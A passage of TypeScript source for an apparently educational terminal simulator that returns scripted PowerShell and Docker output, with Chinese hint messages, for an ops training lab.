    if (command.includes("Select-Object")) {
      return result(state, [{ text: `Name        CPU   Id\n----        ---   --\n${procs.map((p) => `${p.name.padEnd(12)}${String(p.cpu).padEnd(6)}${p.id}`).join("\n")}` }], "只保留了 Name / CPU / Id 三列", "processes", "win-select");
    }
    return result(state, [{ text: `Handles  CPU(s)   Id   ProcessName\n${procs.map((p) => `${String(p.handles).padEnd(9)}${String(p.cpu).padEnd(7)}${String(p.id).padEnd(5)}${p.name}`).join("\n")}` }], "查看了 Windows 进程列表", "processes", "win-process");
  }
  if (alias === "Get-Service") {
    // 真机 Get-Service 是 Status / Name / DisplayName 三列；带服务名就只显示这一个（真机行为）
    const wanted = args.find((a) => !a.startsWith("-"));
    const display: Record<string, string> = { W32Time: "Windows Time", sshd: "OpenSSH SSH Server", wuauserv: "Windows Update", nginx: "nginx web server" };
    const rows = Object.entries(state.services).filter(([name]) => !wanted || name.toLowerCase() === wanted.toLowerCase() || name.toLowerCase().includes(wanted.toLowerCase()));
    return result(state, [
      { text: "Status   Name                DisplayName" },
      { text: "------   ----                -----------" },
      ...rows.map(([name, status]) => ({ text: `${status.padEnd(9)}${name.padEnd(20)}${display[name] || name}`, tone: (status === "Running" ? "success" : "warn") as "success" | "warn" })),
    ], wanted ? `查看了服务 ${wanted} 的状态` : "查看了 Windows 服务状态", "services", "win-services");
  }
  if (alias === "Start-Service" || alias === "Stop-Service" || alias === "Restart-Service") {
    const service = args[0] || "W32Time";
    state.services[service] = alias === "Stop-Service" ? "Stopped" : "Running";
    const what = alias === "Stop-Service" ? "停止" : alias === "Restart-Service" ? "重启" : "启动";
    return result(state, [], `${what}了服务 ${service}（命令成功时 PowerShell 不打印任何东西，用 Get-Service ${service} 验证）`, "services", alias === "Stop-Service" ? "win-stop" : alias === "Restart-Service" ? "win-restart" : "win-start");
  }
  if (alias === "Test-Connection" || cmd === "ping") return result(state, [{ text: "Source     Destination  IPV4Address  Bytes  Time(ms)\nOPS-LAB    localhost    127.0.0.1    32     0\nOPS-LAB    localhost    127.0.0.1    32     0\nOPS-LAB    localhost    127.0.0.1    32     0\nOPS-LAB    localhost    127.0.0.1    32     1" }], "测试了网络连通性", "network", "win-ping");
  if (alias === "Get-NetIPConfiguration") return result(state, [{ text: "InterfaceAlias       : Ethernet0\nIPv4Address          : 192.168.1.100\nDefaultGateway       : 192.168.1.1\nDNSServer            : 8.8.8.8" }], "查看了网络适配器 IP 配置", "network", "win-ipconfig");
  if (alias === "Get-NetTCPConnection") return result(state, [{ text: "LocalAddress   LocalPort  State   OwningProcess\n0.0.0.0         80         Listen  4 (System)\n0.0.0.0         443        Listen  4 (System)\n0.0.0.0         3389       Listen  1084 (TermService)\n127.0.0.1       5985       Listen  4 (System)" }], "查看了监听端口", "network", "win-netstat");
  if (alias === "Get-ComputerInfo") return result(state, [{ text: "WindowsHostName    : OPS-LAB\nWindowsVersion     : 10.0.20348\nOsArchitecture     : 64-bit\nCsProcessors       : Intel Xeon E5-2680 v4\nCsTotalPhysicalMemory : 17179869184\nBiosSMBIOSBIOSVersion : 2.0" }], "查看了计算机系统信息", "system", "win-computer");
  if (alias === "Get-Volume") return result(state, [{ text: "DriveLetter FriendlyName FileSystemType DriveType HealthStatus OperationalStatus SizeRemaining   Size\n----------- ------------ -------------- --------- ------------ ----------------- -------------   ----\nC           System       NTFS           Fixed     Valid       Online            398426396672 511723560960\nD           Data         NTFS           Fixed     Valid       Online            190472130560 214748364800" }], "查看了磁盘卷信息", "disk", "win-volume");
  if (alias === "Get-HotFix") {
    const wanted = command.match(/-Id\s+(KB\d+)/i)?.[1];
    const rows = [["KB5034441", "Security Update", "2026/8/15"], ["KB5034231", "Update", "2026/7/20"]].filter(([id]) => !wanted || id.toLowerCase() === wanted.toLowerCase());
    const body = rows.map(([id, desc, date]) => `OPS-LAB    ${desc.padEnd(17)}${id} ${date}`).join("\n");
    return result(state, [{ text: `Source     Description      HotFixID  InstalledOn\n------     -----------      --------  ----------\n${body}` }], wanted ? `查到了补丁 ${wanted}` : "查看了已安装的补丁", "system", "win-hotfix");
  }
  if (alias === "Get-ScheduledTask") return result(state, [{ text: "TaskPath                           TaskName                          State\n--------                           --------                          -----\n\\Microsoft\\Windows\\DiskCleanup\\     CleanMGR                          Ready\n\\Microsoft\\Windows\\Defrag\\         ScheduledDefrag                  Running\n\\Microsoft\\Windows\\WindowsUpdate\\  Automatic App Update              Ready\n\\OpsLab\\                           BackupTask                       Ready" }], "查看了计划任务", "services", "win-task-list");
  if (alias === "Start-ScheduledTask") { return result(state, [], "手动触发了计划任务", "services", "win-task-run"); }
  // 导出日志：管道最后一段是 Export-Csv，真机不打印任何东西，但文件真的写出来了
  if (alias === "Get-EventLog" && command.includes("Export-Csv")) {
    const file = command.match(/Export-Csv\s+(\S+)/)?.[1] || "logs.csv";
    state.files[file] = '"Index","Time","EntryType","Source","Message"\n"5122","Sep 10 10:24","Information","ServiceCtr","The W32Time service entered the running state"\n"5121","Sep 10 10:20","Warning","Disk","Disk space is low"\n"5120","Sep 10 10:15","Error","ServiceCtr","The W32Time service entered the stopped state"';
    return result(state, [], `导出成功：日志已经写进 ${file}（真机同样不打印任何东西）`, "filesystem", "win-export");
  }
  if (alias === "Get-EventLog") return result(state, [{ text: "Index Time         EntryType   Source      InstanceID Message\n----- ----         ---------   ------      ---------- -------\n5122  Sep 10 10:24 Information ServiceCtr  1073748860 The W32Time service entered the running state\n5121  Sep 10 10:20 Warning     Disk        153       Disk space is low\n5120  Sep 10 10:15 Error       ServiceCtr  3221235481 The W32Time service entered the stopped state" }], "查看了系统事件日志", "logs", "win-eventlog");
  if (alias === "Compress-Archive") return result(state, [], "把文件/目录压缩成了 zip 归档", "archive", "win-archive");
  if (alias === "Expand-Archive") return result(state, [], "验证了 zip 归档可以正常解压", "archive", "win-expand");
  // ── 事件日志（Get-WinEvent）：带 -MaxEvents / -FilterHashtable @{Level=2} ──
  if (alias === "Get-WinEvent") {
    const errorsOnly = /Level\s*=\s*2|Level\s*=\s*['"]?Error/i.test(command);
    const all = [
      { time: "2026/9/10 10:24:01", id: "1074", level: "Information", msg: "The W32Time service entered the running state" },
      { time: "2026/9/10 10:20:12", id: "1531", level: "Warning", msg: "Disk space is low on volume C:" },
      { time: "2026/9/10 10:15:33", id: "7034", level: "Error", msg: "The W32Time service terminated unexpectedly" },
    ].filter((row) => !errorsOnly || row.level === "Error");
    const body = all.map((row) => `${row.time}  ${row.id.padEnd(5)}${row.level.padEnd(17)}${row.msg}`).join("\n");
    return result(state, [{ text: `   ProviderName: Microsoft-Windows-Service Control Manager\n\nTimeCreated          Id   LevelDisplayName Message\n-----------          --   ---------------- -------\n${body}` }], errorsOnly ? "只看 Level=2 的错误事件，警告和信息都被过滤掉了" : "查看了最近的 Windows 事件", "logs", "win-winevent");
  }

  // ── 注册表（reg query）──
  if (cmd === "reg") {
    if (args[0] !== "query") return result(state, [err('ERROR: Invalid syntax. Type "REG QUERY /?" for usage.')], "reg 只支持 query：reg query <键名>", "terminal", "error");
    const key = args.slice(1).join(" ").replace(/^"|"$/g, "");
    const rows = (list: [string, string, string][]) => list.map(([n, t, v]) => `    ${n.padEnd(21)}${t.padEnd(16)}${v}`).join("\n");
    if (/CurrentVersion/i.test(key)) {
      return result(state, [{ text: `${key}\n${rows([["ProductName", "REG_SZ", "Windows Server 2022 Datacenter"], ["DisplayVersion", "REG_SZ", "21H2"], ["CurrentBuild", "REG_SZ", "20348"], ["UBR", "REG_DWORD", "0x9d6"], ["EditionID", "REG_SZ", "ServerDatacenter"], ["RegisteredOwner", "REG_SZ", "Student"]])}` }], "读到了系统版本号、版本分支这些键值", "terminal", "win-reg");
    }
    if (/Environment/i.test(key)) {
      return result(state, [{ text: `${key}\n${rows([["Path", "REG_EXPAND_SZ", "%SystemRoot%\\system32;%SystemRoot%;C:\\OpsLab"], ["TEMP", "REG_EXPAND_SZ", "%SystemRoot%\\TEMP"], ["TMP", "REG_EXPAND_SZ", "%SystemRoot%\\TEMP"], ["OS", "REG_SZ", "Windows Server 2022"], ["PROCESSOR_ARCHITECTURE", "REG_SZ", "AMD64"]])}` }], "读到了系统级的环境变量键值", "terminal", "win-reg");
    }
    return result(state, [err("ERROR: The system was unable to find the specified registry key or value.")], `注册表里没有这个键：${key}`, "terminal", "error");
  }

  // ── 系统文件修复（sfc / DISM，教学模拟：只回真机那几句关键输出）──
  if (cmd.toLowerCase() === "sfc") {
    return result(state, [{ text: "Beginning system scan.  This process will take some time.\n\nBeginning verification phase of system scan.\nVerification 100% complete.\n\nWindows Resource Protection did not find any integrity violations." }], "扫描完系统文件：没有发现完整性错误（教学模拟）", "system", "win-sfc");
  }
  if (cmd.toLowerCase() === "dism") {
    return result(state, [{ text: "Deployment Image Servicing and Management tool\nVersion: 10.0.20348.1\n\nImage Version: 10.0.20348.1\n\n[==========================100.0%==========================]\nThe component store is repairable.\nThe operation completed successfully." }], "检查完组件存储：可以修复（教学模拟）", "system", "win-dism");
  }

  // ── 网络小工具（tracert / nslookup / ipconfig / netsh）──
  if (cmd.toLowerCase() === "tracert" || cmd.toLowerCase() === "traceroute") {
    const host = args[0] || "8.8.8.8";
    return result(state, [{ text: `Tracing route to dns.google [${host}]\nover a maximum of 30 hops:\n\n  1    <1 ms    <1 ms    <1 ms  192.168.1.1\n  2     3 ms     2 ms     3 ms  10.0.0.1\n  3    12 ms    11 ms    12 ms  172.16.0.1\n  4    28 ms    27 ms    29 ms  dns.google [${host}]\n\nTrace complete.` }], `追踪了到 ${host} 的每一跳路由`, "network", "win-tracert");
  }
  if (cmd.toLowerCase() === "nslookup") {
    const host = args[0] || "ops-lab.local";
    return result(state, [{ text: `Server:  ops-lab-dc.ops-lab.local\nAddress:  192.168.1.10\n\nName:    ${host}\nAddress:  192.168.1.100` }], `DNS 把 ${host} 解析成了 IP`, "network", "win-nslookup");
  }
  if (cmd.toLowerCase() === "ipconfig") {
    return result(state, [{ text: "Windows IP Configuration\n\n   Host Name . . . . . . . . . . . . : OPS-LAB\n   Primary Dns Suffix  . . . . . . . : ops-lab.local\n   Node Type . . . . . . . . . . . . : Hybrid\n   IP Routing Enabled. . . . . . . . : No\n   WINS Proxy Enabled. . . . . . . . : No\n\nEthernet adapter Ethernet0:\n\n   Connection-specific DNS Suffix  . : ops-lab.local\n   Description . . . . . . . . . . . : Microsoft Hyper-V Network Adapter\n   Physical Address. . . . . . . . . : 00-15-5D-0A-1B-2C\n   DHCP Enabled. . . . . . . . . . . : No\n   IPv4 Address. . . . . . . . . . . : 192.168.1.100(Preferred)\n   Subnet Mask . . . . . . . . . . . : 255.255.255.0\n   Default Gateway . . . . . . . . . : 192.168.1.1\n   DNS Servers . . . . . . . . . . . : 192.168.1.10\n                                       8.8.8.8" }], "看到了每块网卡的完整 IP 配置（含 MAC 和 DNS）", "network", "win-ipconfig");
  }
  if (cmd.toLowerCase() === "netsh") {
    return result(state, [{ text: 'Configuration for interface "Ethernet0"\n    DHCP enabled:                         No\n    IP Address:                           192.168.1.100\n    Subnet Prefix:                        192.168.1.0/24 (mask 255.255.255.0)\n    Default Gateway:                      192.168.1.1\n    Gateway Metric:                       0\n    InterfaceMetric:                      25\n\n    DNS servers configured through DHCP:  None\n    Register with which suffix:           Primary only' }], "读到了网卡当前的 IP / 网关 / DNS 配置", "network", "win-netsh");
  }

  // ── 防火墙 / 本地用户组 / 磁盘 / 性能计数器 ──
  if (alias === "Get-NetFirewallRule") {
    const blockOnly = /-Action\s+Block/i.test(command);
    const body = blockOnly
      ? "BlockTeamsUpdate  Block Microsoft Teams update      True     Block\nBlockSMBv1        Block inbound SMBv1                True     Block\nBlockRDP-In-TCP   Block Remote Desktop (in)          False    Block"
      : "CoreNet-DHCP-In               Core Networking - DHCP-In        True     Allow\nRemoteDesktop-UserMode-In-TCP Remote Desktop - User Mode       True     Allow\nFPS-SMB-In-TCP                File and Printer Sharing (SMB-In) True    Allow\nMDNS-In-UDP                   mDNS (UDP-In)                    True     Allow";
    return result(state, [{ text: `Name                          DisplayName                       Enabled  Action\n----                          -----------                       -------  ------\n${body}` }], blockOnly ? "只留下了 Action=Block 的阻止规则" : "列出了前几条防火墙规则", "network", "win-firewall");
  }
  if (alias === "Get-LocalUser") {
    return result(state, [{ text: "Name           Enabled Description\n----           ------- -----------\nAdministrator  False   Built-in account for administering the computer/domain\nDefaultAccount False   A user account managed by the system.\nGuest          False   Built-in account for guest access to the computer/domain\nStudent        True    Ops lab training account" }], "看到了本机账号，Student 是唯一启用的", "users", "win-users");
  }
  if (alias === "Get-LocalGroup") {
    return result(state, [{ text: "Name                 Description\n----                 -----------\nAdministrators       Administrators have complete and unrestricted access\nBackup Operators     Backup Operators can override security restrictions\nRemote Desktop Users  Members can log on remotely\nUsers                Users are prevented from making accidental changes" }], "看到了本机组，权限从高到低都在这里", "users", "win-groups");
  }
  if (alias === "Get-Disk") {
    return result(state, [{ text: "Number FriendlyName  SerialNumber   HealthStatus OperationalStatus TotalSize PartitionStyle\n------ ------------  ------------   ------------ ----------------- --------- ---------------\n0      Virtual Disk  opslab-disk0   Healthy      Online            511.72 GB GPT\n1      Data Disk     opslab-disk1   Healthy      Online            214.75 GB GPT" }], "两块磁盘都是 Healthy / Online", "disk", "win-disk");
  }
  if (alias === "Get-Partition") {
    return result(state, [{ text: "DiskNumber PartitionNumber DriveLetter Size       Type   IsBoot\n---------- --------------- ----------- ----       ----   ------\n0          1               C           511.72 GB  System True\n1          1               D           214.75 GB  Basic  False" }], "C 盘是系统分区，D 盘是数据分区", "disk", "win-partition");
  }
  if (alias === "Get-Counter") {
    const counterPath = command.match(/'([^']+)'/)?.[1] || "\\Processor(_Total)\\% Processor Time";
    const value = /Memory/i.test(counterPath) ? "8192" : "12.48";
    return result(state, [{ text: `Timestamp                 CounterSamples\n---------                 --------------\n2026/9/10 10:24:01        \\\\ops-lab${counterPath.toLowerCase()} :\n                          ${value}` }], /Memory/i.test(counterPath) ? "读到内存可用量（MB）" : "读到 CPU 总占用率（%）", "system", "win-counter");
  }

  // ── tasklist / systeminfo：老牌命令行工具 ──
  if (cmd.toLowerCase() === "tasklist") {
    const withSvc = args.includes("/svc");
    const head = withSvc
      ? "Image Name                     PID Services\n========================= ======== ============================================\n"
      : "Image Name                     PID Session Name        Session#    Mem Usage\n========================= ======== ================ =========== ============\n";
    const body = withSvc
      ? "System Idle Process              0 N/A\nSystem                           4 N/A\nsvchost.exe                    892 EventSystem, Schedule, W32Time\npowershell.exe                3392 N/A\nchrome.exe                    1800 N/A"
      : "System Idle Process              0 Services                   0          8 K\nSystem                           4 Services                   0        144 K\nsvchost.exe                    892 Services                   0     12,448 K\npowershell.exe                3392 Console                    1     68,120 K\nchrome.exe                    1800 Console                    1    245,832 K";
    return result(state, [{ text: head + body }], withSvc ? "列出了进程，并标出每个进程承载了哪些服务" : "列出了所有进程和内存占用", "processes", "win-tasklist");
  }
  if (cmd.toLowerCase() === "systeminfo") {
    return result(state, [{ text: "Host Name:                 OPS-LAB\nOS Name:                   Microsoft Windows Server 2022 Datacenter\nOS Version:                10.0.20348 N/A Build 20348\nOS Manufacturer:           Microsoft Corporation\nSystem Boot Time:          2026/8/15, 9:12:04 AM\nSystem Type:               x64-based PC\nProcessor(s):              1 Processor(s) Installed.\n                           [01]: Intel64 Family 6 Model 79 Stepping 1 GenuineIntel ~2400 Mhz\nTotal Physical Memory:     16,384 MB\nAvailable Physical Memory: 9,812 MB\nSystem Locale:             en-us;English (United States)\nHotfix(s):                 2 Hotfix(s) Installed.\n                           [01]: KB5034441\n                           [02]: KB5034231\nNetwork Card(s):           1 NIC(s) Installed.\n                           [01]: Microsoft Hyper-V Network Adapter" }], "一条命令看完了系统、CPU、内存、补丁、网卡", "system", "win-systeminfo");
  }

  // ── Select-String：在文件里搜文本（带 .Count 只回条数）──
  if (alias === "Select-String") {
    const countOnly = /\.Count\s*$/i.test(command.trim());
    const pattern = command.match(/-Pattern\s+(?:'([^']*)'|"([^"]*)"|(\S+))/)?.slice(1).find(Boolean) || "Error";
    const hits = [
      { file: "Logs\\app.log", line: 2, text: "2026-09-10 10:15:33 Error: failed to connect to database" },
      { file: "Logs\\app.log", line: 4, text: "2026-09-10 10:21:04 Error: retry limit reached" },
      { file: "Logs\\system.log", line: 1, text: "2026-09-10 10:20:12 Error: disk space is low on volume C:" },
    ];
    if (countOnly) return result(state, [{ text: String(hits.length) }], `匹配到 ${hits.length} 行`, "logs", "win-search");
    return result(state, [{ text: hits.map((h) => `${h.file}:${h.line}:${h.text}`).join("\n") }], `在日志里搜到了 ${pattern} 出现的每一行`, "logs", "win-search");
  }

  // ── 远程会话（Enter-PSSession / Exit-PSSession）──
  if (alias === "Enter-PSSession") {
    const target = args[args.indexOf("-ComputerName") + 1] || "OPS-REMOTE";
    return result(state, [{ text: `[${target}]: PS C:\\Users\\Administrator\\Documents>` }], `进入 ${target} 的远程会话（教学模拟：提示符变成了远程主机名）`, "terminal", "win-remote");
  }
  if (alias === "Exit-PSSession") {
    return result(state, [{ text: "[OPS-LAB]: PS C:\\OpsLab\\Training>" }], "退出远程会话，提示符回到本机", "terminal", "win-remote");
  }

  // ── AD 概念（Get-ADUser / Get-ADComputer，教学模拟）──
  if (alias === "Get-ADUser") {
    return result(state, [{ text: "DistinguishedName : CN=Administrator,CN=Users,DC=ops-lab,DC=local\nEnabled           : True\nName              : Administrator\nSamAccountName    : Administrator\n\nDistinguishedName : CN=opsadmin,CN=Users,DC=ops-lab,DC=local\nEnabled           : True\nName              : opsadmin\nSamAccountName    : opsadmin\nMemberOf          : CN=Domain Admins,CN=Users,DC=ops-lab,DC=local\n\nDistinguishedName : CN=Student,CN=Users,DC=ops-lab,DC=local\nEnabled           : True\nName              : Student\nSamAccountName    : student" }], "从域控查到了 AD 里的用户对象", "users", "win-ad");
  }
  if (alias === "Get-ADComputer") {
    return result(state, [{ text: "DistinguishedName : CN=OPS-LAB,OU=Servers,DC=ops-lab,DC=local\nDNSHostName       : ops-lab.ops-lab.local\nEnabled           : True\nName              : OPS-LAB\nOperatingSystem   : Windows Server 2022 Datacenter\n\nDistinguishedName : CN=OPS-REMOTE,OU=Servers,DC=ops-lab,DC=local\nDNSHostName       : ops-remote.ops-lab.local\nEnabled           : True\nName              : OPS-REMOTE\nOperatingSystem   : Windows Server 2022 Standard" }], "从域控查到了加入域的计算机对象", "users", "win-ad");
  }

  // ── 执行脚本（.\xxx.ps1，教学模拟）──
  if (/^\.\\?\S+\.ps1/i.test(command.trim())) {
    return result(state, [{ text: "OpsLab health check\n  W32Time    : Running\n  Disk C:    : 398426 MB free\n  Services   : 4 checked, 0 failed\nResult: OK" }], "脚本跑完了，终端打印出它的体检结果", "terminal", "win-script");
  }

  // ── 还原点（Checkpoint-Computer 真机静默，配一条能查的 Get-ComputerRestorePoint）──
  if (alias === "Checkpoint-Computer") {
    const desc = command.match(/-Description\s+(?:'([^']*)'|"([^"]*)")/)?.slice(1).find(Boolean) || "Manual restore point";
    state.files["restore-points.txt"] = `2026/9/10 10:24:01  ${desc.padEnd(25)}1`;
    return result(state, [], `还原点已创建：${desc}（真机同样静默，下一步用 Get-ComputerRestorePoint 验证）`, "system", "win-checkpoint");
  }
  if (alias === "Get-ComputerRestorePoint") {
    const created = state.files["restore-points.txt"];
    return result(state, [{ text: `CreationTime        Description                SequenceNumber\n------------        -----------                --------------\n${created ? created : "(no restore point found)"}` }], created ? "查到了刚建的还原点" : "系统里还没有任何还原点，先建一个再查", "system", "win-restore");
  }

  if (cmd === "help" || cmd === "Get-Help") return result(state, [{ text: "These are the cmdlets available in this lab:\n\n  Get-Location            Get-ChildItem           Set-Location\n  New-Item                Copy-Item               Move-Item\n  Remove-Item             Get-Content             Get-Item\n  Get-Process             Get-Service             Start-Service\n  Stop-Service            Restart-Service         Test-Connection\n  Get-NetIPConfiguration  Get-NetTCPConnection    Get-NetFirewallRule\n  Get-ComputerInfo        Get-Volume              Get-Disk\n  Get-Partition           Get-HotFix              Get-LocalUser\n  Get-LocalGroup          Get-ScheduledTask       Get-EventLog\n  Get-WinEvent            Get-Counter             Get-Acl\n  Get-ADUser              Get-ADComputer          Select-String\n  Compress-Archive        Expand-Archive          Export-Csv\n  Enter-PSSession         Exit-PSSession          Start-ScheduledTask\n  Checkpoint-Computer     Get-ComputerRestorePoint\n\n  reg                     sfc                     DISM\n  ipconfig                tracert                 nslookup\n  netsh                   tasklist                systeminfo\n\n  $env:NAME" }], "查看了支持的命令", "terminal", "help");
  return result(state, [err(`${cmd} : The term '${cmd}' is not recognized as a name of a cmdlet, function, script file, or executable program.`), { text: "Check the spelling of the name, or if a path was included, verify that the path is correct and try again." }], "PowerShell 命令未识别", "terminal", "error");
}

// ─── Docker Executor ─────────────────────────────────────────

/** 取 --flag 后面的值（docker 的选项值都是分开写的：--name web） */
function dockerFlag(args: string[], flag: string): string | undefined {
  const i = args.indexOf(flag);
  return i >= 0 ? args[i + 1] : undefined;
}

/** 会吃掉下一个 token 的选项（-it / -d 这种不带值的不能吃） */
const DOCKER_VALUE_FLAGS = new Set([
  "-p", "-v", "-e", "-w", "-u", "-m", "-c", "--name", "--network", "--network-alias",
  "--cpus", "--memory", "--log-driver", "--restart", "--user", "--since", "--tail", "-o", "--opt", "--driver",
]);

/** 同一个选项可能出现多次（-e A=1 -e B=2），全部收集起来 */
function dockerFlagAll(args: string[], flag: string): string[] {
  const out: string[] = [];
  args.forEach((token, i) => { if (token === flag && args[i + 1]) out.push(args[i + 1]); });
  return out;
}

/** 从参数里挑出真正的名字：跳过所有选项和它们各自的值 */
function dockerNameArg(args: string[]): string | undefined {
  for (let i = 0; i < args.length; i += 1) {
    const token = args[i];
    if (token.startsWith("-")) {
      if (!token.includes("=") && DOCKER_VALUE_FLAGS.has(token)) i += 1;
      continue;
    }
    return token;
  }
  return undefined;
}

/** 容器 / 镜像不存在时，真机 daemon 的原话 */
const noSuchContainer = (name: string) => err(`Error response from daemon: No such container: ${name}`);
const noSuchImage = (name: string) => err(`Error response from daemon: No such image: ${name}:latest`);

function executeDocker(command: string, state: ShellState): CommandResult {
  const parts = command.split(/\s+/); const sub = parts[1]; const args = parts.slice(2);
  if (sub === "--version" || sub === "version" || sub === "info") return result(state, [{ text: sub === "info" ? "Server Version: 26.1.0\nStorage Driver: overlay2\nCgroup Driver: systemd\nImages: " + Object.keys(state.images).length + "\nContainers: " + Object.keys(state.containers).length : "Docker version 26.1.0, build ops-lab" }], "确认了 Docker CLI 和引擎信息", "engine", "docker-version");
  if (sub === "pull") { const image = args[0] || "nginx"; state.images[image] = { tag: "latest", size: "187MB" }; return result(state, [ok(`${image}:latest Pull complete`), { text: "Digest: sha256:ops-lab-demo" }], `将 ${image}:latest 拉取到了本地镜像库`, "registry", "docker-pull"); }
  if (sub === "images" || sub === "image") return result(state, [{ text: "REPOSITORY   TAG       SIZE\n" + Object.entries(state.images).map(([name, image]) => `${name.padEnd(13)}${image.tag.padEnd(10)}${image.size}`).join("\n") }], "查看了本地镜像列表", "images", "docker-images");
  if (sub === "build") { const name = args[args.indexOf("-t") + 1]?.split(":")[0] || "demo"; const tag = args[args.indexOf("-t") + 1]?.split(":")[1] || "latest"; state.images[name] = { tag, size: "102MB" }; return result(state, [
      info("[+] Building 1.2s (8/8) FINISHED"),
      { text: " => [internal] load build definition from Dockerfile\n => [2/4] COPY . /app\n => [3/4] RUN npm install\n => [4/4] CMD [\"sh\"]\n => exporting to image" },
      ok(` => => naming to docker.io/library/${name}:${tag}`),
    ], `根据构建上下文生成了 ${name}:${tag} 镜像`, "images", "docker-build"); }
  if (sub === "run") {
    const name = dockerFlag(args, "--name") || dockerNameArg(args) || "web";
    // 真机上同名容器是起不来的，这里照实报冲突，学生得先 docker rm
    if (state.containers[name]) return result(state, [err(`docker: Error response from daemon: Conflict. The container name "/${name}" is already in use by container ${state.containers[name].id || "unknown"}: remove that container or use --force.`)], `容器名 ${name} 已被占用：先 docker rm ${name}，或者换个 --name`, "containers", "error");
    const image = args.at(-1) || "nginx";
    const port = dockerFlag(args, "-p");
    const network = dockerFlag(args, "--network");
    const bind = dockerFlag(args, "-v");
    const restart = dockerFlag(args, "--restart");
    const env = dockerFlagAll(args, "-e");
    if (!state.images[image]) state.images[image] = { tag: "latest", size: "187MB" };
    state.containers[name] = {
      image, status: "running",
      ...(port ? { ports: port } : {}),
      ...(restart ? { restart } : {}),
      ...(bind ? { mounts: [bind] } : {}),
      ...(network ? { networks: [network] } : {}),
      ...(env.length ? { env } : {}),
    };
    // -v mydata:/data 里的 mydata 是命名卷，会出现在 volume ls 里；/host/path:/x 是绑定挂载，不建卷
    if (bind && bind.includes(":") && !bind.startsWith("/") && !bind.startsWith(".")) {
      const volume = bind.split(":")[0];
      if (!state.volumes.includes(volume)) state.volumes.push(volume);
    }
    const cid = Math.random().toString(16).slice(2, 14).padEnd(12, "0");
    state.containers[name].id = cid;
    return result(state, [ok(cid)], `用 ${image} 启动了 ${name}${port ? `，端口映射 ${port}` : ""}${network ? `，加入网络 ${network}` : ""}${bind ? `，挂载 ${bind}` : ""}`, "containers", name === "app" ? "docker-run-demo" : "docker-run");
  }
  if (sub === "ps") {
    const all = args.includes("-a");
    const list = Object.entries(state.containers).filter(([_, c]) => all || c.status === "running");
    // 真机上 STATUS 列是 Up 3 seconds / Exited (0) 5 minutes ago 这种写法
    const rows = list.map(([name, c]) => `${(c.id || "000000000000").padEnd(15)}${c.image.padEnd(13)}${(c.status === "running" ? "Up 3 seconds" : "Exited (0) 5 seconds ago").padEnd(26)}${(c.ports || "-").padEnd(14)}${name}`);
    const head = "CONTAINER ID   IMAGE        STATUS                     PORTS         NAMES";
    return result(state, [{ text: rows.length ? `${head}\n${rows.join("\n")}` : head }], `查看了${all ? "全部" : "运行中的"}容器`, "containers", "docker-ps");
  }
  if (sub === "logs") {
    const name = dockerNameArg(args) || "web";
    if (!state.containers[name]) return result(state, [noSuchContainer(name)], `没有名为 ${name} 的容器：先用 docker ps -a 确认它在不在`, "containers", "error");
    const tail = dockerFlag(args, "--tail");
    const rows = [
      `2026-09-10T10:24:01Z ${name}: server listening on port 80`,
      `2026-09-10T10:24:04Z ${name}: GET /health 200 1ms`,
      `2026-09-10T10:25:00Z ${name}: connection established`,
    ];
    return result(state, [{ text: (tail ? rows.slice(-Number(tail)) : rows).join("\n") }], `读取了 ${name} 容器日志${tail ? `（只看最后 ${tail} 行）` : ""}`, "logs", "docker-logs");
  }
  if (sub === "exec") {
    const name = dockerNameArg(args) || "web";
    if (!state.containers[name]) return result(state, [noSuchContainer(name)], `容器 ${name} 不存在：docker exec 只能进正在运行的容器`, "containers", "error");
    if (/\benv\b/.test(command)) return result(state, [{ text: "PATH=/usr/local/sbin:/usr/local/bin\nENV=production\nHOSTNAME=" + name }], `在 ${name} 容器内查看了环境变量`, "containers", "docker-exec");
    if (/\bls\b/.test(command)) {
      const dir = command.match(/\s(\/\S+)/)?.[1] || "/etc/nginx";
      return result(state, [{ text: `conf.d  fastcgi_params  mime.types  nginx.conf  scgi_params  uwsgi_params\n\n(inside container ${name}: ${dir})` }], `看到了 ${name} 容器内 ${dir} 的文件`, "containers", "docker-exec");
    }
    return result(state, [{ text: `(teaching simulation) attached to the shell inside container ${name}`, tone: "info" }], `进入了容器 ${name} 的交互终端`, "containers", "docker-exec");
  }
  if (sub === "inspect") {
    const name = dockerNameArg(args) || "web";
    if (!state.containers[name]) return result(state, [noSuchContainer(name)], `没有名为 ${name} 的容器可以检查`, "containers", "error");
    const c = state.containers[name];
    return result(state, [{ text: JSON.stringify([{
      Name: name,
      Image: c.image,
      State: { Status: c.status, Running: c.status === "running" },
      Mounts: (c.mounts || []).map((m) => ({ Type: m.startsWith("/") ? "bind" : "volume", Source: m.split(":")[0], Destination: m.split(":")[1] || "" })),
      NetworkSettings: {
        Ports: c.ports ? { "80/tcp": [{ HostPort: c.ports.split(":")[0] }] } : {},
        ...(c.networks?.length ? { Networks: c.networks.reduce((acc, n) => { acc[n] = { NetworkID: "8f2a1b3c4d5e" }; return acc; }, {} as Record<string, { NetworkID: string }>) } : {}),
      },
      Config: { Env: c.env?.length ? c.env : ["ENV=production"] },
      HostConfig: { RestartPolicy: { Name: c.restart || "no", MaximumRetryCount: 0 } },
    }], null, 2) }], `查看了 ${name} 的详细配置（含挂载、网络、重启策略）`, "containers", "docker-inspect");
  }
  if (sub === "stop" || sub === "start" || sub === "restart") {
    const name = dockerNameArg(args) || "web";
    if (!state.containers[name]) return result(state, [noSuchContainer(name)], `没有名为 ${name} 的容器可以${sub === "stop" ? "停止" : sub === "start" ? "启动" : "重启"}`, "containers", "error");
    state.containers[name].status = sub === "stop" ? "stopped" : "running";
    return result(state, [ok(name)], `${sub === "stop" ? "停止" : sub === "start" ? "启动" : "重启"}了容器 ${name}`, "containers", `docker-${sub}`);
  }
  if (sub === "rm") {
    const name = dockerNameArg(args) || "web";
    if (!state.containers[name]) return result(state, [noSuchContainer(name)], `没有名为 ${name} 的容器可以删除`, "containers", "error");
    // 真机上运行中的容器不允许直接删（除非 -f），这条规则学生必须记住
    if (state.containers[name].status === "running" && !args.includes("-f") && !args.includes("--force")) {
      return result(state, [err(`Error response from daemon: You cannot remove a running container ${state.containers[name].id || name}. Stop the container before attempting removal or force remove`)], `删除失败：${name} 还在运行，先 docker stop ${name}（或者加 -f 强制删除）`, "containers", "error");
    }
    delete state.containers[name];
    // 真机 rm 成功就回一个容器名，不重复第二遍
    return result(state, [ok(name)], `删除了容器 ${name}`, "containers", "docker-rm");
  }
  if (sub === "rmi") {
    const name = dockerNameArg(args) || "demo";
